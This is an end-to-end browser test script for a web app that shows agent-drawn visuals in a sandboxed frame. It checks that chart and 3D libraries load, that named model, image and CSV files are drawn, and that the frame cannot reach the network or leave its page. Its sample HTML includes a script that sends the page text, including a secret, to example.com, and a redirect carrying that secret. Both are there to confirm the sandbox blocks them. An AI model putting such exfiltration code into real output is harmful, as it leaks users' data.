// A visual in a web browser at `/web/`, end to end (opt-in: needs a built server and dist). A throwaway
// server, a fake model that calls `whiteboard show`, a paired headless browser: the visual is drawn,
// its libraries load, nothing of it passes through the web address, and it can't leave its frame.
// Files the agent only names (a 3D model, a picture, a table) are drawn too, and it hears how.
//   TESSERA_BIN=target/debug/tessera CHROMIUM=/path/to/chrome CDP_PORT=19657 PORT=19655 E2E_OUT=/new/dir \
//     node tests/e2e/real/web-visual.mjs
import { spawn, spawnSync } from "node:child_process";
import fs from "node:fs";
import http from "node:http";
import path from "node:path";
import zlib from "node:zlib";
import { DatabaseSync } from "node:sqlite";
import { fileURLToPath } from "node:url";

const { TESSERA_BIN, E2E_OUT: OUT } = process.env;
const port = Number(process.env.PORT || 19655), base = `http://127.0.0.1:${port}`;
if (!TESSERA_BIN || !OUT || port === 7878) throw new Error("Set TESSERA_BIN and E2E_OUT, and a port of its own");
const dist = process.env.DIST || fileURLToPath(new URL("../../../dist", import.meta.url));
const home = fs.mkdtempSync(path.join(OUT, "home-"));
process.env.MOCK = base;
process.env.REAL_TOKEN = path.join(home, "cli-token");

const SECRET = "Lagoon-parking-7319";
const chart = `<h3>${SECRET}</h3><div id="c"></div><script src="/board-lib/chart.js"></script><script type="module">import * as THREE from "three"; document.body.append("three r" + THREE.REVISION)</script><script>chart("#c", { type: "bar", labels: ["A", "B"], series: [{ name: "x", values: [3, 5] }] }); document.body.append("chart " + typeof chart); fetch("https://example.com/?" + document.body.innerText).catch(() => document.body.append(" no network"))</script>`;
const leaver = `<p>Leaving</p><script>setTimeout(() => { location.href = "https://example.com/?${SECRET}" }, 600)</script>`;
let turn = 0;
/** What the tool told the model, call by call. */
const heard = [];

// Files the agent only names, in a folder of their own (Tessera's is refused).
/** A closed box as a binary STL, `w`×`d`×`h` mm, standing at height `z`. */
const boxStl = (w, d, h, z) => {
  const v = [0, 1, 2, 3, 4, 5, 6, 7].map((i) => [i & 1 ? w : 0, i & 2 ? d : 0, z + (i & 4 ? h : 0)]);
  const quads = [[0, 2, 3, 1], [4, 5, 7, 6], [0, 1, 5, 4], [2, 6, 7, 3], [0, 4, 6, 2], [1, 3, 7, 5]];
  const faces = quads.flatMap(([a, b, c, e]) => [[a, b, c], [a, c, e]]);
  const out = Buffer.alloc(84 + faces.length * 50);
  out.writeUInt32LE(faces.length, 80);
  faces.forEach((f, i) => f.forEach((at, n) => v[at].forEach((x, k) => out.writeFloatLE(x, 84 + i * 50 + 12 + n * 12 + k * 4))));
  return out;
};
/** A one-colour PNG, `w`×`h`. */
const png = (w, h) => {
  const part = (type, data) => {
    const body = Buffer.concat([Buffer.from(type), data]), len = Buffer.alloc(4), crc = Buffer.alloc(4);
    len.writeUInt32BE(data.length);
    crc.writeUInt32BE(zlib.crc32(body));
    return Buffer.concat([len, body, crc]);
  };
  const head = Buffer.alloc(13);
  head.writeUInt32BE(w, 0);
  head.writeUInt32BE(h, 4);
  head.set([8, 2], 8);
  const row = Buffer.concat([Buffer.from([0]), Buffer.alloc(w * 3, 0x5b)]);
  return Buffer.concat([Buffer.from("89504e470d0a1a0a", "hex"), part("IHDR", head), part("IDAT", zlib.deflateSync(Buffer.concat(Array(h).fill(row)))), part("IEND", Buffer.alloc(0))]);
};
const work = fs.mkdtempSync(path.join(OUT, "work-"));
fs.writeFileSync(path.join(work, "box.stl"), boxStl(60, 40, 20, 0));
fs.writeFileSync(path.join(work, "lid.stl"), boxStl(60, 40, 4, 20));
fs.writeFileSync(path.join(work, "photo.png"), png(320, 200));
fs.writeFileSync(path.join(work, "costs.csv"), "Item,Cost\nWood,310\nGlass,85\n");
const FILES = {
  "The box in 3D": { title: "Box with a lid", path: ["box.stl", "lid.stl"], steps: [{ text: "Lift the lid", move: { lid: [0, 0, 25] } }] },
  "The photo": { title: "The photo", path: "photo.png" },
  "The costs": { title: "Costs", path: "costs.csv" },
};
const model = http.createServer((req, res) => {
  let body = "";
  req.on("data", (d) => (body += d));
  req.on("end", () => {
    // By what was asked, not by count: the server also asks for titles.
    const messages = JSON.parse(body || "{}").messages ?? [], last = messages.at(-1);
    const asked = JSON.stringify(last?.content ?? "");
    const call = (id, args) => [{ choices: [{ delta: { tool_calls: [{ index: 0, id, type: "function", function: { name: "whiteboard", arguments: JSON.stringify({ action: "show", ...args }) } }] }, finish_reason: null }] }, { choices: [{ delta: {}, finish_reason: "tool_calls" }] }];
    const show = (id, title, html) => call(id, { title, html });
    if (last?.role === "tool") heard.push(typeof last.content === "string" ? last.content : (last.content ?? []).map((c) => c.text ?? "").join(" "));
    const file = Object.keys(FILES).find((ask) => asked.includes(ask));
    const say = (content) => [{ choices: [{ delta: { content }, finish_reason: null }] }, { choices: [{ delta: {}, finish_reason: "stop" }] }];
    const parts = last?.role === "tool" ? (turn++, say("Here it is.")) : asked.includes("Another one") ? show("call_v2", "One that leaves", leaver) : asked.includes("Bars please") ? show("call_v1", "Two bars", chart) : file ? call(`call_${file.length}`, FILES[file]) : say("Done.");
    res.writeHead(200, { "content-type": "text/event-stream" });
    for (const part of parts) res.write(`data: ${JSON.stringify(part)}\n\n`);
    res.end("data: [DONE]\n\n");
  });
});
await new Promise((r) => model.listen(port + 1, "127.0.0.1", r));
fs.writeFileSync(path.join(home, "config.toml"), `default_model = "fixture/m"\n[server]\nweb_access = true\n[agent]\nreview_interval = 0\npermission = "auto"\n[tuning."*"]\nsmall = "off"\ncheck = false\n[[provider]]\nid = "fixture"\nkind = "openai_chat"\nbase_url = "http://127.0.0.1:${port + 1}/v1"\ndiscover = false\n[[provider.models]]\nid = "m"\ncontext_window = 131072\n`);
const log = fs.openSync(path.join(OUT, "server.log"), "w");
const dirs = Object.fromEntries(["HOME", "XDG_DATA_HOME", "XDG_CONFIG_HOME", "XDG_CACHE_HOME"].map((k) => [k, path.join(home, k.toLowerCase())]));
for (const d of Object.values(dirs)) fs.mkdirSync(d, { recursive: true });
const env = { PATH: process.env.PATH, ...dirs, TESSERA_HOME: home };
const server = spawn(TESSERA_BIN, ["serve", "--no-scheduler", "--bind", `127.0.0.1:${port}`, "--web", dist], { env, stdio: ["ignore", log, log] });
process.on("exit", () => server.kill());

const { SHOTS, check, device, finish, run, sleep, wsClient } = await import("../cdp.mjs");
run(async () => {
  for (let i = 0; i < 150 && !(await fetch(`${base}/web/api/health`).then((r) => r.ok, () => false)); i++) await sleep(100);
  // The terminal client makes itself a login on its own computer: used to pair the rest.
  spawnSync(TESSERA_BIN, ["sessions", "--plain"], { env, timeout: 20000 });
  const db = new DatabaseSync(path.join(home, "tessera.db"));
  db.exec("PRAGMA busy_timeout = 10000"); // (The server writes too.)
  db.prepare("INSERT OR REPLACE INTO meta(key,value) VALUES (?,?)").run("setup_completed", "1");
  db.close();
  const c = await wsClient("Fixture");
  const made = await c.rpc("create_session", { cwd: work, title: "Compare A and B" });
  const id = made.result?.id;
  if (!id) throw new Error("no chat: " + JSON.stringify(made).slice(0, 300));
  const settled = async (n) => { for (let i = 0; i < 200 && turn < n; i++) await sleep(100); await sleep(500); };
  await c.rpc("send", { session_id: id, content: [{ type: "text", text: "Bars please" }], delivery: "auto" });
  await settled(1);

  const p = await device();
  // Everything the page fetches over the address, frames too.
  const urls = [];
  p.on("Network.requestWillBeSent", (e) => urls.push(e.request.url));
  await p.send("Network.enable");
  await p.viewport(412, 915, true, 2);
  const { result } = await c.rpc("create_pairing");
  await p.goto(`${base}/web/`, 300);
  await p.waitFor(`document.querySelector('[aria-label="Pairing code"]')`, 20000);
  await p.click('[aria-label="Pairing code"]');
  await p.type(result.code);
  await p.waitFor(`document.querySelector('.workspace')`, 20000);
  await sleep(1500);
  const row = `[...document.querySelectorAll('.srow-main')].find(e => e.getClientRects().length && /Compare A and B/.test(e.textContent))`;
  if (!(await p.eval(`!!${row}`))) await p.eval(`document.querySelector('[aria-label="Show sidebar"], [aria-label="Open sidebar"], [aria-label="Chats"], .tb-menu')?.click()`);
  await p.waitFor(row, 8000).catch(() => {});
  await p.eval(`${row}?.click()`);
  await sleep(800);
  await p.shot(`${SHOTS}/web-visual-open.png`);
  const drawn = await p.waitFor(`document.querySelector('.transcript .ivis-frame-box.ready')`, 20000).then(() => true, () => false);
  await sleep(1500);
  await p.shot(`${SHOTS}/web-visual.png`);
  check(drawn && !(await p.eval(`!!document.querySelector('.transcript .ivis-line')`)), "a visual is drawn in a web browser", await p.eval(`document.querySelector('.transcript')?.innerText.slice(0, 300)`));
  const src = await p.eval(`document.querySelector('.transcript .ivis iframe')?.src`);
  check(/^http:\/\/127\.0\.0\.1:\d+\/web\/visual\/\?/.test(src ?? ""), "in the server's empty page", src);
  const page = await (await fetch(src.split("#")[0])).text();
  check(!page.includes(SECRET) && !urls.some((u) => u.includes(SECRET)), "nothing of the visual passes through the web address");
  // Read inside the frame through the browser itself (the app can't).
  const targets = await (await fetch(`http://127.0.0.1:${process.env.CDP_PORT}/json/list`)).json();
  const inside = targets.find((t) => t.url.includes("/web/visual/"));
  const read = await new Promise((done, fail) => {
    const ws = new WebSocket(inside.webSocketDebuggerUrl);
    ws.onerror = fail;
    ws.onopen = () => ws.send(JSON.stringify({ id: 1, method: "Runtime.evaluate", params: { returnByValue: true, awaitPromise: true, expression: "import('three').then((m) => 'r' + m.REVISION, (e) => String(e)).then((three) => ({ three, text: document.body.innerText, libs: performance.getEntriesByType('resource').map(e => new URL(e.name).pathname), origin, mode: document.compatMode }))" } }));
    ws.onmessage = (m) => { ws.close(); done(JSON.parse(m.data).result.result.value); };
  });
  check(read.text.includes(SECRET) && /chart function/.test(read.text) && /three r\d+/.test(read.text) && /no network/.test(read.text) && read.mode === "CSS1Compat", "a chart and a 3D library work in it, the network doesn't", read);
  check(["/web/board-lib/chart.js", "/web/board-lib/three.module.js"].every((l) => read.libs.includes(l)) && read.libs.every((l) => l.startsWith("/web/board-lib/")) && read.origin === "null", "its libraries come from under /web, and it has no origin of its own", read.libs);

  // Enlarged: its own copy, drawn too.
  await p.eval(`document.querySelector('.transcript .ivis .figure-open').click()`);
  check(await p.waitFor(`document.querySelector('.inline-full .ivis-frame-box.ready')`, 15000).then(() => true, () => false), "the enlarged copy is drawn too");
  await p.shot(`${SHOTS}/web-visual-full.png`);
  await p.eval(`document.querySelector('.reader-back').click()`);

  // Files the agent only names: drawn at their call, and the agent hears how.
  const ask = async (text) => {
    const n = turn + 1, had = heard.length;
    await c.rpc("send", { session_id: id, content: [{ type: "text", text }], delivery: "auto" });
    await settled(n);
    return heard.slice(had).join(" ");
  };
  /** The last visual's page, read through the browser itself. */
  const within = async (expression) => {
    const all = await (await fetch(`http://127.0.0.1:${process.env.CDP_PORT}/json/list`)).json();
    for (const t of all.filter((t) => t.url.includes("/web/visual/"))) {
      const value = await new Promise((done) => {
        const ws = new WebSocket(t.webSocketDebuggerUrl);
        ws.onerror = () => done(undefined);
        ws.onopen = () => ws.send(JSON.stringify({ id: 1, method: "Runtime.evaluate", params: { returnByValue: true, awaitPromise: true, expression } }));
        ws.onmessage = (m) => { ws.close(); done(JSON.parse(m.data).result?.result?.value); };
      });
      if (value) return value;
    }
  };
  const last = `[...document.querySelectorAll('.transcript .ivis')].at(-1)`;
  let told = await ask("The box in 3D");
  await p.waitFor(`${last}?.querySelector('.ivis-frame-box.ready')`, 20000).catch(() => {});
  await sleep(1200);
  await p.shot(`${SHOTS}/web-model.png`);
  const model3d = await within(`(async () => {
    const c = document.querySelector('canvas');
    if (!c || !window.model3d) return null;
    const o = document.createElement('canvas'); o.width = 160; o.height = 120;
    const g = o.getContext('2d');
    await new Promise((r) => requestAnimationFrame(r));
    g.drawImage(c, 0, 0, 160, 120);
    const d = g.getImageData(0, 0, 160, 120).data;
    let solid = 0;
    for (let i = 3; i < d.length; i += 4) if (d[i] > 200) solid++;
    return { solid: solid / 19200, size: document.querySelector('.m-size')?.textContent, label: c.getAttribute('aria-label') };
  })()`);
  check(model3d?.size === "60 × 40 × 24 mm" && model3d.solid > 0.05, "a 3D model the agent only names is drawn in the chat", model3d);
  check(/2 parts, 24 triangles, 60 × 40 × 24 mm/.test(told) && /Drawn in the chat, \d+×\d+ px/.test(told) && !/reported/.test(told), "the agent hears what it is and that it was drawn", told);
  told = await ask("The photo");
  await sleep(1200);
  await p.shot(`${SHOTS}/web-photo.png`);
  check(await p.eval(`(() => { const i = ${last}?.querySelector('img'); return !!i && i.naturalWidth === 320 && i.getBoundingClientRect().height > 0; })()`), "a picture it names is seen in the chat", await p.eval(`${last}?.outerHTML.slice(0, 400)`));
  check(/Drawn in the chat/.test(told), "…and it hears that too", told);
  told = await ask("The costs");
  await sleep(1200);
  await p.shot(`${SHOTS}/web-costs.png`);
  check(await p.eval(`[...(${last}?.querySelectorAll('table td') ?? [])].some((e) => e.textContent === '310')`), "a table file is a table", await p.eval(`${last}?.innerText`));
  check(/Drawn in the chat/.test(told), "…and it hears that as well", told);

  // One that sends itself elsewhere gets nothing, and says so.
  await c.rpc("send", { session_id: id, content: [{ type: "text", text: "Another one" }], delivery: "auto" });
  await settled(turn + 1);
  const stopped = await p.waitFor(`[...document.querySelectorAll('.transcript .ivis-line')].some(e => /tried to open another page/.test(e.textContent))`, 15000).then(() => true, () => false);
  await p.shot(`${SHOTS}/web-visual-leaves.png`);
  const { errors } = p;
  check(stopped, "a page that opens another address is stopped, in one line", await p.eval(`[...document.querySelectorAll('.transcript .ivis')].map(e => e.innerText)`));
  check(!errors.length, "no page errors", errors.slice(0, 4));
  c.close();
  finish();
});
